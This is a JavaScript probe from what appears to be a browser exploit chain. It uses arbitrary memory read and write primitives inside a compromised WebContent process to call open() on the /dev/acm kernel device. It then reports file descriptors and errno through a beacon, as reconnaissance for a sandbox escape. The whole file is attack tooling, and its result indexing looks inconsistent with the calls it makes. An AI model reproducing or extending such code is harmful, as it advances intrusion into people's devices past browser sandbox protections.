// probe332 — can WebContent open /dev/acm? (read-only reachability check)
// The ACM module (Audio Compute Manager) is the only kernel path that calls
// gbase_gvmsw_open + gbase_map for the calling process's vmid. Before any
// ioctl work, check the sandbox allows the device at all.
// R0: open("/dev/acm", O_RDWR) then errno.
globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;
let P = 0, fd = -1, err = -1, e1 = -1;
function poc_prepare() {
  const s = '/dev/acm'; P = malloc(16);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i));
  write8(P + s.length, 0);
  const s2 = '/dev/acm0'; const Q = malloc(16);
  for (let i = 0; i < s2.length; i++) write8(Q + i, s2.charCodeAt(i));
  write8(Q + s2.length, 0);
  globalThis.POC_EXTRA = Q;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  return [
    { rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open_acm' },
    { address: t.errno_fn, args: [], tag: 'errno' },
    { rax: 5, address: t.syscall_wrapper, args: [POC_EXTRA, 2], tag: 'open_acm0' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV;
  if (v[1] !== null) fd = Number(BigInt.asIntN(64, v[1]));
  if (v[2] !== null) {
    try { e1 = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0); } catch (x) { e1 = -2; }
  }
  if (v[3] !== null) err = Number(BigInt.asIntN(64, v[3]));
  return true;
}
function poc_finish() {
  beacon('P332', `acm_fd=${fd}|acm0_fd=${err}|errno=${e1}`);
}
